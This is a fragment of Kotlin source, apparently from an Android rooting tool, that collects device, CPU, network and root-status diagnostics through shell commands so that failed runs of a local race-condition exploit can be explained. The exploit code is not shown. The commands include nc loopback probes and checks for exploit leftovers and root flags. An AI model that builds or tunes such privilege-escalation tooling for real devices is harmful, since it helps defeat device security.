        return result
    }

    /** 高频轮询专用：不写命令日志，避免 waitForIdle/runExploit 刷屏 */
    private fun execSafe(cmd: String, timeoutMs: Int = 30_000): String =
        try { exec(cmd, timeoutMs, log = false).stdout } catch (e: Throwable) { "" }

    /**
     * 启动自检 + 详细设备信息采集。走 shell（Shizuku）只读命令，不依赖 root，
     * 便于在竞态失败后从日志直接判断卡在门1（socket/网络栈）还是门2（CPU/时序）。
     * 返回多行文本，每行以 "DIAG " 开头，方便 grep。
     */
    fun dumpBootDiagnostics(): String {
        val lines = ArrayList<String>()
        fun add(tag: String, cmd: String) {
            val v = execSafe(cmd).trim().replace('\n', ' ')
            lines.add("DIAG $tag=${v.ifEmpty { "<empty>" }}")
        }
        // ---- 身份 / 芯片 ----
        add("model", "getprop ro.product.model; getprop ro.product.board")
        add("brand", "getprop ro.product.brand; getprop ro.product.manufacturer")
        add("soc_platform", "getprop ro.board.platform")
        add("soc_chipset", "getprop ro.hardware.chipset; getprop ro.chipname")
        add("android", "getprop ro.build.version.release; getprop ro.build.version.sdk")
        add("display_id", "getprop ro.build.display.id")
        add("boot_id", "cat /proc/sys/kernel/random/boot_id")
        add("kernel", "cat /proc/version")
        // ---- CPU 拓扑（关键：CPU 编号到物理核映射）----
        add("cpu_present", "cat /sys/devices/system/cpu/present 2>/dev/null")
        add("cpu_possible", "cat /sys/devices/system/cpu/possible 2>/dev/null")
        add("cpu_online", "cat /sys/devices/system/cpu/online 2>/dev/null")
        add("cpu_freqs", "for c in /sys/devices/system/cpu/cpu[0-9]*; do f=\$c/cpufreq/cpuinfo_max_freq; [ -r \$f ] && echo \"\$(basename \$c):\$(cat \$f)\"; done")
        add("cpu_clusters", "for c in /sys/devices/system/cpu/cpu[0-9]*; do p=\$c/topology/physical_package_id; [ -r \$p ] && echo \"\$(basename \$c):pkg\$(cat \$p)\"; done")
        add("cpu_capacity", "for c in /sys/devices/system/cpu/cpu[0-9]*; do p=\$c/cpu_capacity; [ -r \$p ] && echo \"\$(basename \$c):\$(cat \$p)\"; done")
        // ---- 内存 / 负载 ----
        add("meminfo", "grep -E 'MemTotal|MemAvailable|SwapTotal' /proc/meminfo")
        add("loadavg", "cat /proc/loadavg")
        add("uptime", "cat /proc/uptime")
        // ---- 门1：网络栈 / loopback / 端口（ve=99 诊断核心）----
        add("lo_addr", "ip -6 addr show lo 2>/dev/null | head -3")
        add("lo_route", "ip -6 route show table local 2>/dev/null | grep -E '::1|lo' | head -3")
        add("ipv6_enabled", "cat /proc/sys/net/ipv6/conf/all/disable_ipv6 2>/dev/null; cat /proc/sys/net/ipv6/conf/lo/disable_ipv6 2>/dev/null")
        add("port_range", "cat /proc/sys/net/ipv4/ip_local_port_range 2>/dev/null")
        add("tcp_mem", "cat /proc/sys/net/ipv4/tcp_mem 2>/dev/null")
        add("tcp_tw_reuse", "cat /proc/sys/net/ipv4/tcp_tw_reuse 2>/dev/null")
        // 直接测 ::1 回环 TCP 连接：toybox nc 支持 -6；连本机任意未监听端口会立即 refused，
        // 只要不是 EADDRNOTAVAIL 类错误就说明回环栈正常。nc 探测 1 端口看返回码区分。
        add("loopback_connect", "nc -6 -z -w 2 ::1 1 >/dev/null 2>&1; rc=\$?; if [ \$rc -eq 1 ]; then echo LOOPBACK_STACK_OK_REFUSED; elif [ \$rc -eq 0 ]; then echo LOOPBACK_PORT_OPEN; else echo \"LOOPBACK_FAIL_rc=\$rc\"; fi")
        add("race_port_probe", "for p in 20000 20001 24096; do nc -6 -z -w 1 ::1 \$p >/dev/null 2>&1; echo \"\$p:rc\$?\"; done")
        add("fd_limit", "ulimit -n")
        // ---- Root 通道 / 竞态残留 ----
        add("su_check", "command -v su 2>/dev/null || echo NO_SU")
        add("ksu_module", "grep -i kernelsu /proc/modules 2>/dev/null | head -2")
        add("pwn_residue", "pgrep -a pwn_stage 2>/dev/null | head -3 || echo NO_PWN")
        add("flags", "ls -l /data/local/tmp/SLIDE_FLAG /data/local/tmp/ROOTED_FLAG /data/local/tmp/pwn_auto.log 2>/dev/null")
        return lines.joinToString("\n")
    }

    data class ExecResult(val exitCode: Int, val stdout: String, val stderr: String)
}
